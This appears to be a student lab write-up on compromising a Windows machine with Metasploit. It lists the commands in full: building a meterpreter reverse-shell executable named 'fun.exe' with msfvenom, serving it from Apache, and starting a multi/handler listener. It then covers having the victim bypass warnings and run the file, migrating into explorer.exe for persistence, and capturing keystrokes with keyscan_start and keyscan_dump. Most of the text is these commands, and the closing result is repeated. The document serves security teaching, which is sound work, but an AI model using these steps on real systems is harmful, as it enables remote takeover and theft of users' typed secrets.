# Compromising-windows-using-Metasploit
Compromising windows using Metasploit
# Metasploit
Compromising windows using Metasploit

# AIM:

To Compromise windows using Metasploit .

## DESIGN STEPS:

### Step 1:

Install kali linux either in partition or virtual box or in live mode

### Step 2:

Investigate on the various categories of tools as follows:

### Step 3:

Open terminal and try execute some kali linux commands

## EXECUTION STEPS AND ITS OUTPUT:

Find the attackers ip address using ifconfig
## OUTPUT:

![Alt text](img/01-ifconfig.png)
## STARTING METASPLOIT


![Alt text](img/5-ifconfig.png)

msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.2 -f exe > fun.exe
## OUTPUT:
![Alt text](img/6-ifconfig.png)

copy the fun.exe into the apache /var/www/html folder
## OUTPUT:
![Alt text](img/7-ifconfig.png)

Start apache server
sudo systemctl apache2 start
## OUTPUT:
![Alt text](img/4-ifconfig.png)

Check the status of apache2
## OUTPUT:

![Alt text](img/8-ifconfig.png)

Invoke msfconsole:
## OUTPUT:

![Alt text](img/9-ifconfig.png)
Type help or a question mark "?" to see the list of all available commands you can use inside msfconsole.
## OUTPUT:


![Alt text](img/10.png)
Starting a command and control Server
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0

## OUTPUT:
![Alt text](img/11.png)



On the target Windows machine, open a Web browser and open this URL, replacing the IP address with the IP address of your Kali machine:
http://192.168.1.2/fun.exe  ( Replace IP address appropriately)
The file "fun.exe" downloads. 
## OUTPUT:

Bypass any warning boxes, double-click the file, and allow it to run.
## OUTPUT:


<img width="572" height="102" alt="image" src="https://github.com/user-attachments/assets/afb1b9bd-6780-49a7-9bba-a630dd0eb0b4" />

On kali/parrot give the command exploit
## OUTPUT:

<img width="505" height="177" alt="image" src="https://github.com/user-attachments/assets/39de246f-c47d-4d9c-b667-7b022b0b84b6" />


To see a list of processes, at the meterpreter > prompt, execute this command:
ps  ⇒ can see the fun.exe process running with pid 1156
## OUTPUT:
<img width="442" height="420" alt="image" src="https://github.com/user-attachments/assets/840c048a-297c-4ace-be6b-502c359a0930" />



The Metasploit shell is running inside the "fun.exe" process. If the user closes that process, or logs off, the connection will be lost.
To become more persistent, we'll migrate to a process that will last longer.
Let's migrate to the winlogon process.
At the meterpreter > prompt, execute this command:

migrate -N explorer.exe
## OUTPUT:

<img width="515" height="383" alt="image" src="https://github.com/user-attachments/assets/452de20b-7bc7-47e1-8c5d-549b00592625" />

at meterpreter > prompt, execute this command:
netstat
A list of network connections appears, including one to a remote port of 4444, as highlighted in the image below.
Notice the "PID/Program name" value for this connection, which is redacted 
## OUTPUT:


<img width="1687" height="932" alt="image" src="https://github.com/user-attachments/assets/392b66ee-ccd8-4b8c-be8f-abd8e82362f1" />

Post Exploitation
The target is now owned. Following are meterpreter commands for key capturing in the target machine
keyscan_start	Begins capturing keys typed in the target. On the Windows target, open Notepad and type in some text, such as your name.
## OUTPUT:



<img width="408" height="362" alt="image" src="https://github.com/user-attachments/assets/c01609c7-1993-4ab7-bfd1-12e0e632eb28" />

keyscan_dump	Shows the keystrokes captured so far


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.
